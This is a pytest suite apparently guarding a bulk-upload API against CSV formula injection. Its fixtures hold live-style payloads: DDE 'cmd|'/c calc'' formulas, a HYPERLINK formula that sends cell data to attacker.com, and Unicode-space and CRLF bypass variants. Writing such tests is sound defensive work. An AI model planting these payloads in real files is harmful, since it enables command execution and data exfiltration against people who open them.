# Copyright (c) 2024-2025 ARTEMIS INNOVATIONS (PTY) LTD
# All Rights Reserved
#
# This software is the confidential and proprietary information of
# ARTEMIS INNOVATIONS (PTY) LTD.

"""
CRITICAL SECURITY TESTS: CSV Formula Injection Prevention

Tests for OWASP A03:2021 Injection vulnerability in CSV uploads.
Verifies that Excel formulas in CSV fields are properly escaped/sanitized
before being saved or exported.

Risk: User uploads CSV with malicious formula → User exports to Excel →
Formula executes when opened → RCE/Data exfiltration

Run in Docker:
    docker-compose exec api pytest tests/test_negative_security_csv_injection.py -v
"""
import pytest
from httpx import AsyncClient
from bson import ObjectId


pytestmark = pytest.mark.asyncio


class TestCSVFormulaInjectionPrevention:
    """Test prevention of formula injection attacks in CSV parsing."""

    async def test_csv_formula_equals_prefix_sanitized(
        self, client: AsyncClient, authenticated_client, test_project
    ):
        """Test that formulas starting with = are escaped."""
        # Malicious CSV with formula prefix
        malicious_csv = b"""topic,channel,custom_instructions
=2+5,blog,Create blog post
=cmd|'/c calc'!A1,instagram,Instagram caption
"""
        # Upload via CSV bulk endpoint
        response = await authenticated_client.post(
            f"/api/v1/projects/{test_project['_id']}/bulk-upload",
            files={"file": ("malicious.csv", malicious_csv, "text/csv")}
        )

        assert response.status_code in [200, 201], f"Upload failed: {response.text}"
        data = response.json()

        # Verify: formulas are escaped or rejected
        if "rows" in data:
            for row in data["rows"]:
                if "topic" in row:
                    # Should NOT start with = or @
                    assert not row["topic"].startswith("="), \
                        f"Formula not escaped: {row['topic']}"
                    assert not row["topic"].startswith("@"), \
                        f"Formula not escaped: {row['topic']}"

    async def test_csv_formula_at_prefix_sanitized(
        self, authenticated_client, test_project
    ):
        """Test that formulas starting with @ are escaped."""
        malicious_csv = b"""topic,channel
@SUM(1+9)*cmd|'/c calc'!A1,blog
"""
        response = await authenticated_client.post(
            f"/api/v1/projects/{test_project['_id']}/bulk-upload",
            files={"file": ("malicious.csv", malicious_csv, "text/csv")}
        )

        assert response.status_code in [200, 201]
        data = response.json()

        if "rows" in data:
            for row in data["rows"]:
                if "topic" in row:
                    assert not row["topic"].startswith("@"), \
                        f"@formula not escaped: {row['topic']}"

    async def test_csv_formula_plus_prefix_sanitized(
        self, authenticated_client, test_project
    ):
        """Test that formulas starting with + are escaped."""
        malicious_csv = b"""topic,channel
+1+1+cmd|'/c calc'!A1,blog
"""
        response = await authenticated_client.post(
            f"/api/v1/projects/{test_project['_id']}/bulk-upload",
            files={"file": ("malicious.csv", malicious_csv, "text/csv")}
        )

        assert response.status_code in [200, 201]
        data = response.json()

        if "rows" in data:
            for row in data["rows"]:
                if "topic" in row:
                    assert not row["topic"].startswith("+"), \
                        f"+formula not escaped: {row['topic']}"

    async def test_csv_formula_hyphen_prefix_sanitized(
        self, authenticated_client, test_project
    ):
        """Test that formulas starting with - are escaped."""
        malicious_csv = b"""topic,channel
-1+9,blog
"""
        response = await authenticated_client.post(
            f"/api/v1/projects/{test_project['_id']}/bulk-upload",
            files={"file": ("malicious.csv", malicious_csv, "text/csv")}
        )

        assert response.status_code in [200, 201]
        data = response.json()

        if "rows" in data:
            for row in data["rows"]:
                if "topic" in row:
                    # Leading hyphen in formula context should be escaped
                    assert not row["topic"].startswith("-"), \
                        f"-formula not escaped: {row['topic']}"

    async def test_csv_exported_formulas_are_escaped(
        self, authenticated_client, test_project
    ):
        """Test that exported CSV has formulas escaped (not raw)."""
        # Create a post with potentially formula-like content
        response = await authenticated_client.post(
            f"/api/v1/projects/{test_project['_id']}/posts",
            json={
                "topic": "=2+5",  # User input with formula-like content
                "channel": "blog",
                "targetLength": 500
            }
        )

        assert response.status_code in [200, 201]
        post_id = response.json()["id"]

        # Export posts to CSV
        export_response = await authenticated_client.get(
            f"/api/v1/projects/{test_project['_id']}/export/csv"
        )

        assert export_response.status_code == 200
        csv_content = export_response.text

        # Verify formula is escaped in CSV export
        # Should be: '=2+5 or "=2+5" or \\=2+5, NOT: =2+5
        assert "=2+5" not in csv_content or csv_content.count("'=2+5") > 0 or \
               csv_content.count('"=2+5') > 0, \
            "Formula not escaped in CSV export"

    async def test_csv_injection_via_custom_instructions(
        self, authenticated_client, test_project
    ):
        """Test formula injection in custom_instructions field."""
        malicious_csv = b"""topic,channel,custom_instructions
Normal Topic,blog,=1+1 - this is an instruction
"""
        response = await authenticated_client.post(
            f"/api/v1/projects/{test_project['_id']}/bulk-upload",
            files={"file": ("malicious.csv", malicious_csv, "text/csv")}
        )

        assert response.status_code in [200, 201]
        data = response.json()

        if "rows" in data:
            for row in data["rows"]:
                if "custom_instructions" in row:
                    # Instructions should NOT start with formula prefixes
                    instr = row["custom_instructions"]
                    assert not instr.startswith("="), \
                        f"Formula in custom_instructions not escaped: {instr}"

    async def test_csv_null_byte_injection(
        self, authenticated_client, test_project
    ):
        """Test that null bytes in CSV are handled safely."""
        malicious_csv = b"""topic,channel
Normal\x00Topic,blog
"""
        response = await authenticated_client.post(
            f"/api/v1/projects/{test_project['_id']}/bulk-upload",
            files={"file": ("malicious.csv", malicious_csv, "text/csv")}
        )

        # Should either reject or sanitize null bytes
        assert response.status_code in [200, 201, 400]

        if response.status_code == 200:
            data = response.json()
            if "rows" in data:
                for row in data["rows"]:
                    for field_value in row.values():
                        assert "\x00" not in field_value, \
                            f"Null byte not sanitized in {field_value}"


class TestCSVInjectionErrorMessages:
    """Test that error messages don't reveal formula injection attempts."""

    async def test_csv_formula_injection_error_message_safe(
        self, authenticated_client, test_project
    ):
        """Test that error messages for formula injection are user-friendly."""
        malicious_csv = b"""topic,channel
=HYPERLINK("http://attacker.com/steal?data="&A1,"Click"),blog
"""
        response = await authenticated_client.post(
            f"/api/v1/projects/{test_project['_id']}/bulk-upload",
            files={"file": ("malicious.csv", malicious_csv, "text/csv")}
        )

        if response.status_code >= 400:
            data = response.json()
            error_message = data.get("detail", "")

            # Error message should NOT expose the malicious payload
            assert "HYPERLINK" not in error_message, \
                "Error message exposes attack payload"
            assert "attacker.com" not in error_message, \
                "Error message exposes attack domain"


class TestCSVInjectionEdgeCases:
    """Test edge cases in formula injection prevention."""

    async def test_csv_formula_with_unicode_spaces(
        self, authenticated_client, test_project
    ):
        """Test formula injection using Unicode spaces to bypass filters."""
        # Unicode space (U+00A0) or other whitespace
        malicious_csv = b"""topic,channel
\xc2\xa0=2+5,blog
"""
        response = await authenticated_client.post(
            f"/api/v1/projects/{test_project['_id']}/bulk-upload",
            files={"file": ("malicious.csv", malicious_csv, "text/csv")}
        )

        assert response.status_code in [200, 201]
        data = response.json()

        if "rows" in data:
            for row in data["rows"]:
                if "topic" in row:
                    # Should strip Unicode spaces and detect formula
                    topic = row["topic"].strip()
                    assert not topic.startswith("="), \
                        f"Formula with Unicode space not escaped: {repr(topic)}"

    async def test_csv_formula_multiline_injection(
        self, authenticated_client, test_project
    ):
        """Test multiline formula injection via CRLF injection."""
        # Multiline formula: newline + formula on next line
        malicious_csv = b"""topic,channel
Normal Topic\r\n=2+5,blog
"""
        response = await authenticated_client.post(
            f"/api/v1/projects/{test_project['_id']}/bulk-upload",
            files={"file": ("malicious.csv", malicious_csv, "text/csv")}
        )

        assert response.status_code in [200, 201]
        data = response.json()

        if "rows" in data:
            for row in data["rows"]:
                if "topic" in row:
                    # Should not contain unescaped formulas
                    assert not row["topic"].startswith("="), \
                        f"Multiline formula injection not prevented: {row['topic']}"

    async def test_csv_formula_in_quoted_field(
        self, authenticated_client, test_project
    ):
        """Test that formulas in quoted fields are still escaped."""
        # CSV format: quoted fields should still be sanitized
        malicious_csv = b'''topic,channel
"=2+5",blog
"=cmd|'/c calc'!A1","instagram"
'''
        response = await authenticated_client.post(
            f"/api/v1/projects/{test_project['_id']}/bulk-upload",
            files={"file": ("malicious.csv", malicious_csv, "text/csv")}
        )

        assert response.status_code in [200, 201]
        data = response.json()

        if "rows" in data:
            for row in data["rows"]:
                if "topic" in row:
                    # Quoted fields should also be sanitized
                    assert not row["topic"].startswith("="), \
                        f"Formula in quoted field not escaped: {row['topic']}"
